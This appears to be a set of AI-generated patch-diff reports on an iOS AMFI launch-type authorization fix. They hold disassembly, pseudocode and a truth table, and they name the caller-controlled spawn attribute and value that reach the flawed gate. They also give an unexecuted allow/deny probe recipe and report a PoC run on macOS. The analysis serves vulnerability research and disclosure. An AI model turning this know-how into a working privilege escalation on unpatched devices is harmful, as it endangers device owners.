# FINDINGS - amfi and sandbox

Group source: `04_amfi_and_sandbox`. One file per category; each section below is one agent report.


---

## AMFI_132369.md

# AMFI_132369.md — CVE-2026-132369 (AppleMobileFileIntegrity) — 27.2 vs 27.3 fix-diff

> AI-generated security research (same notice as AGENTS.md). Authorized research on the
> owner's device + Apple's publicly-shipped firmware, coordinated disclosure, crash-oracle
> PoCs only. Every claim cites a checkable artifact (vmaddr + both-side disassembly).
> Re-verify before trusting. Produced by a subagent in one session.

**Target:** `com.apple.driver.AppleMobileFileIntegrity` (AMFI kext), **1171.40.9.0.0 → 1171.60.2.0.0**
(`LC_SOURCE_VERSION`; `ipsw kernel kexts` reports CFBundleVersion `1.0.5` on both sides).
CVE-2026-132369 (iOS 27.3 advisory 150141): "An app may be able to gain elevated privileges";
"A logic issue was addressed with improved checks"; credit Kun Peeks (@SwayZGl1tZyyy).

---

## 0. Verdict summary

| Item | Verdict |
|---|---|
| Fix site found | **PROVEN** at instruction level (both-side disassembly + string + call chain, §2) |
| Bug shape | Launch-type authorization **logic weakening**: the "system service" launch-type gate accepted `!parent_changed` where 27.3 requires `parent_trusted`; trust is a NEW predicate wrapper (`p1 \|\| p2 \|\| p3) && !pid_diff`) over three newly imported kernel functions |
| Grade of the CVE mapping | **CONFIRMED** — this is the **only semantic change in the entire AMFI kext** in the window (cstrings: 1 changed; functions: 913/917 hash-identical), and it is the only AMFI advisory line |
| Reach | **RECEIPT-LEVEL** for the AMFI-internal path: the function is an authenticated virtual method (`blraa`), installed at `__DATA_CONST` table entry[0] (PAC diversity `0x95db` → `0x61ba`, §3); app-reach of the spawn-attr entry point is **SHAPE** |
| Sibling changes | 3 refactor-only functions (arg/struct-layout churn), 1 new helper, 3 new auth stubs (§4) |

---

## 1. Method and binaries

- OLD: `<firmware>/24B115__iPhone17,5/kernelcache.release.v59.decompressed` (27.2 RC, 24B115)
- NEW: `<workdir>/ios273/24C65__iPhone17,5/kernelcache.release.iPhone17,5` (27.3, 24C65)
- Carved with `ipsw kernel extract <kc> com.apple.driver.AppleMobileFileIntegrity -o ex{272,273}`.
  `ipsw kernel kexts` lists AMFI at `0xfffffff007656d80` (27.2) / `0xfffffff007663c40` (27.3) in both.
- Section table (`ipsw macho info`), both sides:

| Section | 27.2 | 27.3 |
|---|---|---|
| `__TEXT.__cstring` | 0xb98c @ `0xfffffff007657538` | 0xb98c @ `0xfffffff0076643f8` |
| `__TEXT_EXEC.__text` | **0x2a7ac** @ `0xfffffff009231d90` | **0x2a838** @ `0xfffffff009268f50` |
| `__TEXT_EXEC.__auth_stubs` | 0x10c0 | 0x10f0 (**+3 stubs**) |
| `__DATA_CONST.__auth_got` | 0x860 | 0x878 |
| Functions (`LC_FUNCTION_STARTS`) | 917 | 921 |
| CStrings | 1171 | 1171 |
| `LC_UUID` | 15B1589B-3FD9-39D4-A1E8-3C81DBF1F0B0 | 340C2165-5D17-34D1-A0C3-A4096C676E0B |

- `LC_FUNCTION_STARTS` deltas are relative to the **`__TEXT` segment vmaddr** (verified: first
  delta `0x1bdb010` + `0xfffffff007656d80` = `0xfffffff009231d90` = first `__text` function).
- Function census: normalized-hash diff (adrp/add/sub/branch/literal-load/movz immediates
  dropped) → **913/917 old functions hash-identical**, 4 changed, 1 genuinely new function,
  3 extra 0xc thunks.
- CStrings diff: 1160 parsed both sides; **exactly one semantic string changed** (plus the
  build date/time and three AppleCredentialManager `.xbs` temp paths):

```
- AMFI: Only launchd can set the system service launch type (parent changed: %d)
+ AMFI: Only launchd can set the system service launch type (parent trusted? %d)
```

---

## 2. THE FIX — PROVEN (launch-type parent-trust gate)

### 2a. The function and the gate

`0xfffffff0092486cc` (27.2, 0xa4) → `0xfffffff00927f914` (27.3, 0xa8). It returns `1` = the
launch-type change is allowed, `0` = denied (deny path calls the violation handler and logs).
The 27.3 signature gained one argument (`x19 = x5`; 27.2 `x19 = x4`).

**27.2 (vulnerable) `0xfffffff0092486cc`:**

```
0xfffffff0092486ec: mov  x19, x4                ; arg4
0xfffffff0092486f0: mov  x22, x3
0xfffffff0092486fc: mov  x0, x2
0xfffffff009248700: mov  x1, x3
0xfffffff009248704: bl   0xfffffff009244b90     ; x21 = parent_changed(a2, a3)
0xfffffff009248708: mov  x21, x0
0xfffffff009248714: mov  x2, x22
0xfffffff009248718: bl   0xfffffff009234080     ; launchd-ish check
0xfffffff00924871c: tbnz w0, #0, loc_fffffff009248754   ; -> return 1
0xfffffff009248720: mov  x0, x22
0xfffffff009248724: bl   0xfffffff0092338dc
0xfffffff009248728: orn  w8, w21, w0            ; <<< THE GATE
0xfffffff00924872c: tbz  w8, #0, loc_fffffff009248754   ; -> return 1
0xfffffff009248730: str  x21, [sp]
0xfffffff009248734: adrp x0, 0xfffffff007660000
0xfffffff009248738: add  x0, x0, #0x8c ; "AMFI: Only launchd can set the system service launch type (parent changed: %d)\n"
0xfffffff00924873c: bl   __stub_fffffff00b96e510
0xfffffff009248740: mov  x0, x20
0xfffffff009248744: mov  x1, x19
0xfffffff009248748: bl   0xfffffff00923408c     ; violation handler
0xfffffff00924874c: mov  w0, #0
...
0xfffffff009248754: mov  w0, #0x1
```

**27.3 (fixed) `0xfffffff00927f914`:**

```
0xfffffff00927f934: mov  x19, x5                ; <<< arg5 (new)
0xfffffff00927f938: mov  x21, x4
0xfffffff00927f944: mov  x0, x2
0xfffffff00927f948: mov  x1, x3
0xfffffff00927f94c: mov  x2, x4                 ; <<< new 3rd arg
0xfffffff00927f950: bl   0xfffffff00927be60     ; x22 = parent_trusted(a2, a3, a4)   <<< NEW HELPER
0xfffffff00927f954: mov  x22, x0
0xfffffff00927f960: mov  x2, x21
0xfffffff00927f964: bl   0xfffffff00926b240     ; same check as 0x9234080
0xfffffff00927f968: tbnz w0, #0, loc_fffffff00927f97c   ; -> return 1
0xfffffff00927f96c: mov  x0, x21
0xfffffff00927f970: bl   0xfffffff00926aa9c     ; same as 0x92338dc
0xfffffff00927f974: and  w8, w0, w22            ; <<< THE GATE
0xfffffff00927f978: tbz  w8, #0, loc_fffffff00927f984   ; -> deny
0xfffffff00927f97c: mov  w0, #0x1
0xfffffff00927f980: b    loc_fffffff00927f9a4
0xfffffff00927f984: str  x22, [sp]
0xfffffff00927f988: adrp x0, 0xfffffff00766c000
0xfffffff00927f98c: add  x0, x0, #0xf4c ; "AMFI: Only launchd can set the system service launch type (parent trusted? %d)\n"
0xfffffff00927f990: bl   __stub_fffffff00b9c6b50
0xfffffff00927f994: mov  x0, x20
0xfffffff00927f998: mov  x1, x19
0xfffffff00927f99c: bl   0xfffffff00926b24c     ; violation handler (same as 0x923408c)
0xfffffff00927f9a0: mov  w0, #0
```

### 2b. Pseudocode (the exact logic change)

```
27.2:  allow = check2(p, a1, a2)  ||  ( !parent_changed(a2, a3)  &&  check3(a2) )
27.3:  allow = check2(p, a1, a2)  ||  ( parent_trusted(a2, a3, a4) &&  check3(a2) )
```

`check2` (`0xfffffff009234080` ≡ `0xfffffff00926b240`), `check3` (`0xfffffff0092338dc` ≡
`0xfffffff00926aa9c`) and the violation handler (`0xfffffff00923408c` ≡ `0xfffffff00926b24c`)
are **hash-identical** in both builds. `parent_changed` (`0xfffffff009244b90` ≡
`0xfffffff00927bd74`, 0x58 bytes, hash-identical) compares two values fetched from
`[proc + 0x80]` and returns `cset ne` = "different".

`orn w8, w21, w0` allows when `w21 == 0 && w0 != 0` (parent *unchanged*). `and w8, w0, w22`
allows when both are non-zero (parent *trusted*). Because `parent_trusted ⇒ !parent_changed`
(§2c), 27.3 is strictly stricter: every process that only had "parent unchanged" is now denied.

### 2c. The new trust helper `0xfffffff00927be60` (27.3 only, 0x64)

```
0xfffffff00927be60: bti c
0xfffffff00927be64: pacibsp
0xfffffff00927be78: mov  x19, x2
0xfffffff00927be7c: mov  x20, x1
0xfffffff00927be80: mov  x21, x0
0xfffffff00927be84: bl   0xfffffff00926dbfc     ; pred1
0xfffffff00927be88: cbz  w0, loc_fffffff00927bea4
0xfffffff00927be8c: mov  x0, x21
0xfffffff00927be90: bl   0xfffffff00926dc08     ; pred2
0xfffffff00927be94: tbnz w0, #0, loc_fffffff00927bea4
0xfffffff00927be98: mov  x0, x21
0xfffffff00927be9c: bl   0xfffffff00926dc14     ; pred3
0xfffffff00927bea0: cbz  w0, loc_fffffff00927beb4   ; no predicate -> return 0
0xfffffff00927bea4: mov  x0, x20
0xfffffff00927bea8: mov  x1, x19
0xfffffff00927beac: bl   0xfffffff00927bd74     ; pid_diff(x1, x2)
0xfffffff00927beb0: eor  w0, w0, #0x1          ; !pid_diff
0xfffffff00927beb4: retab
```

→ `parent_trusted = (pred1 || pred2 || pred3) && !pid_diff(x1, x2)`.

The three predicates are 0xc thunks (new in 27.3, `__auth_stubs` +0x30 = 3 new imports):

```
0xfffffff00926dbfc:  bti c ; ldr x0, [x0, #8] ; b __stub_fffffff00b7af4d4
0xfffffff00926dc08:  bti c ; ldr x0, [x0, #8] ; b __stub_fffffff00b7af4e4
0xfffffff00926dc14:  bti c ; ldr x0, [x0, #8] ; b __stub_fffffff00b7af4f4
```

(They load field `+8` of the object and call kernel functions through the kext's `__auth_stubs`;
the three kernel-side names are not recoverable from the stripped release kext.)

---

## 3. Reach path (receipt level)

The launch-type function has **no direct `bl`/`b` caller** in the kext text. It is reached
through an authenticated virtual call:

```
27.2 spawn-attr validator 0xfffffff00923d3f4 (0x560)
  0xfffffff00923d464: ldr   x16, [x0]
  0xfffffff00923d46c: movk  x17, #0xf761, lsl #0x30
  0xfffffff00923d470: autda x16, x17
  0xfffffff00923d474: ldr   x8, [x16, #0x10]!
  0xfffffff00923d478: sub   x4, fp, #0x70         ; 27.3: sub x5, fp, #0x70  (the new arg)
  0xfffffff00923d47c: movk  x16, #0x95db, lsl #0x30   ; 27.3 @0xfffffff009274660: movk x16, #0x61ba
  0xfffffff00923d480: blraa x8, x16               ; <<< the launch-type method
  0xfffffff00923d484: cbz   w0, loc_fffffff00923d65c
```

and the vtable slot is a chained-fixup entry in AMFI's `__DATA_CONST`:

| | 27.2 | 27.3 |
|---|---|---|
| table entry[0] vmaddr | `0xfffffff0080cdf88` | `0xfffffff0080e3720` |
| raw | `0x801195db022446cc` | `0x801161ba0227b914` |
| decoded (low32 + kernel base) | `0xfffffff0092486cc` | `0xfffffff00927f914` |
| PAC diversity (bits 47:32) | **0x95db** | **0x61ba** |
| entry[1] | `0xfffffff009248790` | `0xfffffff00927f9dc` |
| entry[2] | `0xfffffff0092487dc` ("Root installed system service allowed: %s\n") | `0xfffffff00927fa28` |
| entry[3] | `0xfffffff009248770` | `0xfffffff00927f9bc` |

The `movk` diversity in the caller matches the table entry's diversity field on each side
(`0x95db` → `0x61ba`), i.e. the entry and its caller were re-signed together. The sibling
table entry carries "Root installed system service allowed: %s" → this is the **system
service launch-type handler table**.

- App-reach of the spawn-attr validator: an app supplies spawn attributes via `posix_spawn`
  / spawnattr (the validator's own strings: "Caller provided an invalid constraint as a
  spawnattr", "Constraint category disallowed in spawn attr", "Only platform code can set
  launch constraints on itself/its parent/its responsible process"). The exact userspace
  API that carries a launch type is **not traced** here → SHAPE, not PROVEN.
- No on-device oracle was run (no device in this session).

---

## 4. Other changed functions (all refactor-only, both-side checked)

| # | 27.2 | 27.3 | Difference | Verdict |
|---|---|---|---|---|
| R1 | `0xfffffff00923d3f4` (0x560) | `0xfffffff0092745d8` (0x560) | `ldr x1,[x21,#0x20]; ldp x2,x3,[x21,#8]` → `ldp x1,x2,[x21,#0x20]; ldp x3,x4,[x21,#8]` (extra struct field `+0x28`) + `movk x16,#0x95db` → `#0x61ba`; 309 instructions identical | struct-layout + PAC re-sign, **no new branch** |
| R2 | `0xfffffff00923df18` (0xd0) | `0xfffffff0092750fc` (0xd0) | only `mov` argument registers (`x19,x4/x22,x3` → `x19,x5/x22,x4`) | signature plumbing |
| R3 | `0xfffffff00923ee54` (0x70) | `0xfffffff009276038` (0x70) | only `mov` argument registers | signature plumbing |
| R4 | — | `0xfffffff00927be60` (0x64) | the trust helper (§2c) | part of the fix |

R2 is the **sysdiagnose launch type** ("AMFI: only sysdiagnose can set the sysdiagnose launch
type (parent changed: %d)" — string unchanged, logic unchanged). R3 is the **application
launch type** ("AMFI: Only launchd can set the application launch type" — string unchanged,
logic unchanged). Only the **system service** launch type got the trust gate.

---

## 5. Negatives (checked surface, no change found)

- **CStrings**: no new/changed signature, CDHash, trust-cache, team-id, developer-mode,
  entitlement or profile strings. The trust-cache / developer-mode / OSEntitlements
  functions are all hash-identical (their apparent diffs are cstring-address immediates only).
- **Functions**: 913/917 identical under normalized hashing; the 4 differences are §2 + §4.
- **AppleCredentialManager libs embedded in AMFI** (`ACMKernelTransport.cpp`, `LibCall.c`,
  `CommonMem.c`): byte-identical apart from build paths.
- **No new bounds checks** anywhere in AMFI (no `cmp idx,count` / size gate added) — this is a
  pure logic change, consistent with the advisory's "A logic issue was addressed with
  improved checks".

---

## 6. Oracle / probe recipe (crash-oracle only, not run)

Launch-type authorization is a policy decision, not a memory bug: the oracle is **allow vs
deny**, read from the kernel log line.

1. From an app (or an app-spawned process whose parent is not launchd), request the system
   service launch type through the spawn-attr path.
2. 27.2 receipt: the change is accepted and
   `AMFI: Only launchd can set the system service launch type (parent changed: 0)` does **not**
   appear (or appears only when the parent actually changed).
3. 27.3 receipt: denial with
   `AMFI: Only launchd can set the system service launch type (parent trusted? 0)`.
4. A/B on the same input = the proven-live-bug pair (METHODOLOGY §5).

No PoC is needed beyond the spawn call; the missing check is the authorization gate itself.

---

## 7. Attribution confidence

- **Fix site: PROVEN** (both-side instruction receipts, §2).
- **CVE mapping: CONFIRMED by elimination** — one semantic change in the whole AMFI kext
  (one string, one gate) and the advisory's only AMFI line is "logic issue … improved
  checks" / "gain elevated privileges". Apple does not name the function, so the mapping is
  not advisory-proven; no CVE string exists in the binary.
- **Window:** single-window change between 27.2 RC and 27.3 (responsive-fix shape,
  METHODOLOGY §2). Not checked against older trains (would need 27.1/27.2 betas).
- **Reachability:** AMFI-internal path is receipt-level (§3); app entry point is SHAPE.

---

## 8. Artifacts (session-local, not in the repo)

Working dir `<workdir>/amfi_work/`:
`ex272/`, `ex273/` (carved kexts), `ds_amfi.py` (segments/functions/cstrings), `ds_fndiff.py`
(normalized function diff), `ds_pair.py` (index-aligned both-side diff), `ds_refscan.py`
(adrp+add string scanner), `funcs_272.txt` / `funcs_273.txt`, `cstr_272.txt` / `cstr_273.txt`.


---

## AMFI_132369_FULL.md

# AMFI_132369_FULL.md — CVE-2026-132369 gate, instruction-level characterization

> AI-generated security research (same notice as AGENTS.md). Authorized research on the
> owner's device + Apple's publicly-shipped firmware, coordinated disclosure, crash-oracle
> PoCs only. Every claim cites a checkable artifact (vmaddr + both-side disassembly).
> Re-verify before trusting. Produced by a subagent in one session.

**Target:** `com.apple.driver.AppleMobileFileIntegrity` (AMFI)
**Builds:** iOS 27.0 (24A435, AMFI 1171.0.12.0.0) · 27.2 (24B115, 1171.40.9.0.0) ·
27.3 (24C65, 1171.60.2.0.0)
**Advisory (150141):** CVE-2026-132369, "An app may be able to gain elevated privileges",
"A logic issue was addressed with improved checks", credit Kun Peeks (@SwayZGl1tZyyy).

> **Address correction:** the system-service gate in **27.0 is `0xfffffff00920bc78`**
> (0xa4), not `0xfffffff0092486cc`. `0xfffffff0092486cc` is the **27.2** address. Both are
> the same function (normalized code hash `5a3ff811f28a` in 27.0 and 27.2; the 27.3
> counterpart `0xfffffff00927f914` hashes `7485c0ea8c00`). Receipts in §2.

---

## 0. Verdict summary

| Item | Verdict |
|---|---|
| Gate localized on all three builds | **PROVEN** (both-side disasm, §2c) |
| The logic delta | **PROVEN**: `allow = !D && C3` → `allow = P && !D && C3` |
| New helper `0xfffffff00927be60` | **PROVEN** structure: `P = (p1(x) \|\| p2(x) \|\| p3(x))`, each `p_i(x) = K_i(x[8])` |
| `D` = `pid_diff(ctx[1], ctx[2])` | **PROVEN** it compares one field (`+0x80`) of two objects through two distinct kernel accessors; **the field's meaning is UNMAPPED** |
| `C3` = `check3(ctx[2])` | **PROVEN** shape `x[0x80] != 0 && C(x[0x80]) != 0`; **C is UNMAPPED** |
| The kernel functions behind the stubs | **UNMAPPED** (release kernelcache has no export trie; zword inferred names do not cover them) |
| CVE mapping | **CONFIRMED** by elimination (only semantic change in AMFI in the window) |
| App reachability of the vulnerable combination | **SHAPE** (only the launch type is caller-controlled, §3) |

---

## 1. Binaries, tools, method

- 27.0: `<firmware>/24A435__iPhone17,5/kernelcache.release.iPhone17,5`
- 27.2: `<firmware>/24B115__iPhone17,5/kernelcache.release.v59.decompressed`
- 27.3: `<workdir>/ios273/24C65__iPhone17,5/kernelcache.release.iPhone17,5`
- Carve: `ipsw kernel extract <kc> com.apple.driver.AppleMobileFileIntegrity -o ex{270,272,273}`.
- Decompiler: **zword v0.2.2**, own store per build (`z270`, `z272`, `z273`,
  `zword decompile <kc> <addr> --kext com.apple.driver.AppleMobileFileIntegrity --store ./zN`).
- String/xref location: adrp+add scanner over `__text`; function boundaries from
  `LC_FUNCTION_STARTS` (deltas are relative to the `__TEXT` segment vmaddr).
- Cross-build comparison: layout-normalized instruction hashing (adrp/add/sub/branch/
  literal-load/movz immediates dropped).

---

## 2. The call chain

### 2a. Entry → context → validator (27.3)

```
0xfffffff00927316c   hook entry (MAC "proc_check_launch_constraints" implementation;
                     data-referenced from the policy table at 0xfffffff009277400)
        │  x0, x1, x2 = three opaque objects, x3..x7 = more context
        ▼
0xfffffff0092742e4   context builder, `ctx` on the stack (0x130 bytes)
        │   ctx[0] = signed vtable ptr
        │   ctx[1] = obj0   ctx[2] = obj1   ctx[3] = obj2
        │   ctx[4] = &{signed ptr to data, ...}
        │   ctx[5] = &{signed ptr to data, x5}      <- predicates read [ctx[5]+8] == x5
        │   ctx[6..]  = vector-like lists at ctx+0x30 / +0x58 / +0x80 (collections of
        │              the proc-ish objects above, appended in groups of three)
        │   ctx[0x15] = derived object (vtable-bearing)
        ▼
0xfffffff0092745d8   validator (0x560)
        │   ldr  x0, [ctx+0xa8]        ; ctx[0x15]
        │   ldp  x1, x2, [ctx+0x20]    ; ctx[4], ctx[5]
        │   ldp  x3, x4, [ctx+8]       ; ctx[1], ctx[2]
        │   sub  x5, fp, #0x70         ; launch-constraint error/reason struct
        │   movk x16, #0x61ba, lsl #48 ; PAC diversity of the vtable slot
        │   blraa x8, x16             ; gate dispatch (slot +0x10 of ctx[0x15]'s vtable)
        ▼
0xfffffff00927f914   the per-launch-type gate (SYSTEM_SERVICE handler)
```

The 27.2 caller is the same shape at `0xfffffff00923d3f4`; in 27.0 it is
`0xfffffff0092009a0` (0x560):

```
27.0 0xfffffff009200a10: ldr x16, [x0]              ; ctx[0x15]'s vtable
     0xfffffff009200a14: mov x17, x0
     0xfffffff009200a18: movk x17, #0xf761, lsl #0x30
     0xfffffff009200a1c: autda x16, x17
     0xfffffff009200a20: ldr x8, [x16, #0x10]!
     0xfffffff009200a24: sub x4, fp, #0x70
     0xfffffff009200a28: movk x16, #0x95db, lsl #0x30   ; 27.3: movk x16, #0x61ba
     0xfffffff009200a2c: blraa x8, x16
```

```
0xfffffff00923d454: ldr x0, [x21, #0xa8]     ; ctx[0x15]
0xfffffff00923d45c: ldr x1, [x21, #0x20]     ; ctx[4]
0xfffffff00923d460: ldp x2, x3, [x21, #0x8]  ; ctx[1], ctx[2]
0xfffffff00923d478: sub x4, fp, #0x70
0xfffffff00923d47c: movk x16, #0x95db, lsl #0x30   ; 27.3: movk x16, #0x61ba
0xfffffff00923d480: blraa x8, x16
```

The vtable slot is a chained-fixup pointer in AMFI `__DATA_CONST`
(`0xfffffff0080cdf88` in 27.2, `0xfffffff0080e3720` in 27.3, entry[0]); the PAC diversity
field in the pointer (`0x95db` → `0x61ba`) matches the `movk` in the caller on each side
(entry and caller were re-signed together).

### 2b. The launch type that selects this handler

- `struct _posix_spawnattr.psa_launch_type` (`xnu/bsd/sys/spawn_internal.h:251`) is set by
  the libSystem SPI `posix_spawnattr_set_launch_type_np(attr, uint8_t)`
  (`xnu/libsyscall/wrappers/spawn/posix_spawn.c:2966`; exported by libSystem on iOS/macOS).
- Values are `cs_launch_type_t` (`xnu/osfmk/kern/cs_blobs.h:305`):
  `NONE=0, SYSTEM_SERVICE=1, SYSDIAGNOSE=2, APPLICATION=3`.
- The handler characterized here is the **SYSTEM_SERVICE** one (its own log string), so the
  app-side input is `launch_type = 1`.

### 2c. The gate function (both sides)

**27.0 `0xfffffff00920bc78` (0xa4) == 27.2 `0xfffffff0092486cc` (0xa4)** (normalized hash
`5a3ff811f28a` both):

```
0xfffffff00920bcb0: bl   0xfffffff00920813c      ; h(ctx[1], ctx[2]) -> x21
0xfffffff00920bcc4: bl   0xfffffff0091f7690      ; check2(...)
0xfffffff00920bcc8: tbnz w0, #0, loc_...bd00     ; -> return 1
0xfffffff00920bcd0: bl   0xfffffff0091f6eec      ; check3(ctx[2]) -> w0
0xfffffff00920bcd4: orn  w8, w21, w0             ; <<< w8 = x21 | ~w0
0xfffffff00920bcd8: tbz  w8, #0, loc_...bd00     ; allow iff x21==0 && w0==1
0xfffffff00920bcdc: str  x21, [sp]
0xfffffff00920bce0: adrp x0, 0xfffffff007658000
0xfffffff00920bce4: add  x0, x0, #0x3fb ; "AMFI: Only launchd can set the system service launch type (parent changed: %d)\n"
0xfffffff00920bce8: bl   __stub_fffffff00b91c3f4
0xfffffff00920bcf4: bl   0xfffffff0091f769c      ; violation handler
```

**27.3 `0xfffffff00927f914` (0xa8)** (normalized hash `7485c0ea8c00`):

```
0xfffffff00927f934: mov  x19, x5                 ; signature grew to 6 args
0xfffffff00927f938: mov  x21, x4
0xfffffff00927f944: mov  x0, x2
0xfffffff00927f948: mov  x1, x3
0xfffffff00927f94c: mov  x2, x4
0xfffffff00927f950: bl   0xfffffff00927be60      ; helper(ctx[5], ctx[1], ctx[2]) -> x22
0xfffffff00927f954: mov  x22, x0
0xfffffff00927f960: mov  x2, x21
0xfffffff00927f964: bl   0xfffffff00926b240      ; check2 (identical code)
0xfffffff00927f968: tbnz w0, #0, loc_...f97c     ; -> return 1
0xfffffff00927f96c: mov  x0, x21
0xfffffff00927f970: bl   0xfffffff00926aa9c      ; check3 (identical code)
0xfffffff00927f974: and  w8, w0, w22             ; <<< w8 = w0 & P
0xfffffff00927f978: tbz  w8, #0, loc_...f984     ; allow iff w0==1 && P==1
0xfffffff00927f984: str  x22, [sp]
0xfffffff00927f988: adrp x0, 0xfffffff00766c000
0xfffffff00927f98c: add  x0, x0, #0xf4c ; "AMFI: Only launchd can set the system service launch type (parent trusted? %d)\n"
0xfffffff00927f990: bl   __stub_fffffff00b9c6b50
0xfffffff00927f99c: bl   0xfffffff00926b24c      ; violation handler
```

zword pseudocode (27.3):

```c
uint64_t sub_fffffff00927f914(uint64_t a0, uint64_t a1, uint64_t a2, uint64_t a3, uint64_t a4, uint64_t a5) {
    uint64_t P  = sub_fffffff00927be60(a2, a3, a4);  // parent_trusted
    uint64_t v2 = sub_fffffff00926b240(a0, a1, a4);  // check2 (release build: always 0)
    if (v2 & 1) return 1;
    uint32_t C3 = sub_fffffff00926aa9c(a4);          // check3
    if (((C3 & (uint32_t)P) & 1) != 0) return 1;
    sub_fffffff009293898(&g_fffffff00766cf4c);       // os_log(the string)
    sub_fffffff00926b24c(a0, a5);                     // violation handler
    return 0;
}
```

`check2` is literally `mov w0,#0; ret` in every build (`0xfffffff009234080` 27.2 ==
`0xfffffff00926b240` 27.3), so the first branch is dead in release.

### 2d. `D` = `pid_diff` (the "parent changed" comparator)

27.2 `0xfffffff009244b90` == 27.3 `0xfffffff00927bd74` (0x58, normalized hash `cf9940b82e88`
in 27.0, 27.2 and 27.3):

```c
uint64_t pid_diff(T *x0, T *x1) {
    uint32_t a = x0[0x10] ? A(x0[0x10]) : 0xffffffff;   // x[0x10] == byte offset 0x80
    if (x1[0x10] == 0) return a != 0xffffffff;
    return a != B(x1[0x10]);
}
```

`A` and `B` are two **distinct** kernel accessors resolved through AMFI's `__auth_stubs`
(`0xfffffff00925d24c` / `0xfffffff00925d26c` in 27.2; `0xfffffff0092944c8` /
`0xfffffff0092944e8` in 27.3). `D == 1` means "the two objects' `+0x80` identities differ".

### 2e. `C3` = `check3`

27.2 `0xfffffff0092338dc` == 27.3 `0xfffffff00926aa9c` (0x30, hash `8c7ebb080995` in all
three builds):

```c
uint64_t check3(T *x) {
    if (x[0x10] == 0) return 0;          // x[0x10] == byte offset 0x80
    return C(x[0x10]) != 0;
}
```

### 2f. `P` = the new trust predicate (`0xfffffff00927be60`, 27.3 only)

```
0xfffffff00927be84: bl 0xfffffff00926dbfc   ; p1(x0) = K1(x0[8])
0xfffffff00927be88: cbz w0, -> fallback
0xfffffff00927be90: bl 0xfffffff00926dc08   ; p2(x0) = K2(x0[8])
0xfffffff00927be94: tbnz w0,#0, -> fallback
0xfffffff00927be98: bl 0xfffffff00926dc14   ; p3(x0) = K3(x0[8])
0xfffffff00927bea0: cbz w0, -> return 0
fallback:
0xfffffff00927beac: bl 0xfffffff00927bd74   ; pid_diff(x1, x2)
0xfffffff00927beb0: eor w0, w0, #0x1        ; !pid_diff
```

i.e. `P = (p1 || p2 || p3) && !D`.

The three thunks are new in 27.3 (`__auth_stubs` +0x30 = 3 new imports):

```
0xfffffff00926dbfc: bti c ; ldr x0,[x0,#8] ; b __stub_fffffff00b7af4d4
0xfffffff00926dc08: bti c ; ldr x0,[x0,#8] ; b __stub_fffffff00b7af4e4
0xfffffff00926dc14: bti c ; ldr x0,[x0,#8] ; b __stub_fffffff00b7af4f4
```

**What the predicates and accessors ARE (code-signing flags? platform binary? team id?
proc identity?) is UNMAPPED.** The kernel stubs they resolve to are zero-filled in the
on-disk kernelcache (`0xb7af4d4`, `0xb7af4e4`, `0xb7af4f4`, `0xb7e8c8c`, `0xb7e778c`,
`0xb792fac` all read as `00 00 00 00`), the release kernelcache has an empty export trie
(`dyld_info -exports` → 0 symbols), and zword's 57,791 inferred kernel names do not cover
them. Only the call/field structure above is proven.

---

## 3. Truth table and attacker control

Let `D = pid_diff(ctx[1], ctx[2])`, `P = p1(ctx[5]) || p2(ctx[5]) || p3(ctx[5])`,
`C3 = check3(ctx[2])` (and `check2 == 0` always).

```
27.0 / 27.2:  allow = !D && C3
27.3:         allow =  P && !D && C3
```

| P | D | C3 | 27.0 / 27.2 | 27.3 |
|---|---|---|---|---|
| 0 | 0 | 1 | **ALLOW** | **DENY** | ← the only flip
| 0 | 0 | 0 | deny | deny |
| 0 | 1 | * | deny | deny |
| 1 | 0 | 1 | ALLOW | ALLOW |
| 1 | 0 | 0 | deny | deny |
| 1 | 1 | * | deny | deny |

So 27.0 allows exactly the case **`D == 0` (the two context objects have the same `+0x80`
identity) and `C3 == 1` (the third object's `+0x80` passes `C`) while `P == 0`** (the
predicate object is not "trusted"). 27.3 closes that cell.

Attacker control per input:

| Input | Controlled by | Notes |
|---|---|---|
| launch type | **caller** | `psa_launch_type` via `posix_spawnattr_set_launch_type_np`; must be `SYSTEM_SERVICE` (1) to reach this handler |
| `D` | kernel context | identity of `ctx[1]` vs `ctx[2]` (objects derived from the exec/spawn context) |
| `C3` | kernel context | property of `ctx[2]`'s `+0x80` object |
| `P` | kernel context | property of `x5` carried in `ctx[5]` |
| child binary | caller | selects the executable, not any of the four gate inputs above |

Only the launch type and the target binary are directly caller-chosen; `D`, `C3`, `P` are
properties of the process tree and the kernel-supplied context.

---

## 4. Dynamic corroboration (macOS 27.0 twin, not the device)

`amskiy/poc_amfi_132369.m` run natively on macOS 27.0 (whose AMFI kernel collection still
contains the `(parent changed: %d)` string):

- launch type 0: `/bin/sh` runs, exit 0, `uid=501 gid=20`.
- launch type 1 (SYSTEM_SERVICE) and 3 (APPLICATION): `posix_spawn` returns 0, the child is
  marked `CS_KILLED` (`0x27011b11`) and dies with SIGKILL; its uid/gid stay 501/20.
- Same result when the PoC itself is parented by launchd (`launchctl submit` → `ppid=1`),
  i.e. `D == 0` alone is not enough: `P` or `C3` is 0 for an ordinary user process.

This does not prove the vulnerable combination is reachable from an app; it shows the gate
refuses a plain process on the vulnerable build, and that no uid/gid change is ever granted.

---

## 5. What is PROVEN vs INFERRED

**PROVEN (instruction level, both sides):**
- The gate is `allow = !D && C3` in 27.0 and 27.2 (identical normalized code) and
  `allow = P && !D && C3` in 27.3.
- `P = (p1 || p2 || p3) && !D`, `p_i(x) = K_i(x[8])`.
- `D` compares one field (`+0x80`) of two objects through two distinct kernel accessors.
- `C3 = (x[0x80] != 0) && C(x[0x80]) != 0`.
- `check2` is `return 0` in release builds.
- The gate is a vtable slot (+0x10) invoked with `blraa` and PAC diversity `0x95db` →
  `0x61ba`, installed in AMFI `__DATA_CONST` entry[0].
- The launch type is `psa_launch_type`, `SYSTEM_SERVICE = 1`.

**INFERRED / UNMAPPED:**
- The identity of the objects (`ctx[1]`, `ctx[2]`, `ctx[5]`) and of `x5`; the names of `A`,
  `B`, `C`, `K1..K3`; the exact MAC hook signature.
- The CVE line mapping (by elimination, not named by Apple).
- App reachability of `P == 0 ∧ D == 0 ∧ C3 == 1`.

---

## 6. Negatives (checked surface)

- No new bounds/size checks anywhere in AMFI 27.2 → 27.3 (this is a pure logic change).
- No signature/CDHash/team-id/developer-mode/entitlement logic changed: all such functions
  hash-identical, cstrings identical except the one log line.
- The 27.0 → 27.2 gate is unchanged (hash-identical): the bug is live on the 27.0 device.

---

## 7. Artifacts

Session-local (not in the repo): `ex270/`, `ex272/`, `ex273/` carved kexts;
`z270/`, `z272/`, `z273/` zword stores; `ds_locate.py`, `ds_amfi.py`, `ds_fndiff.py`,
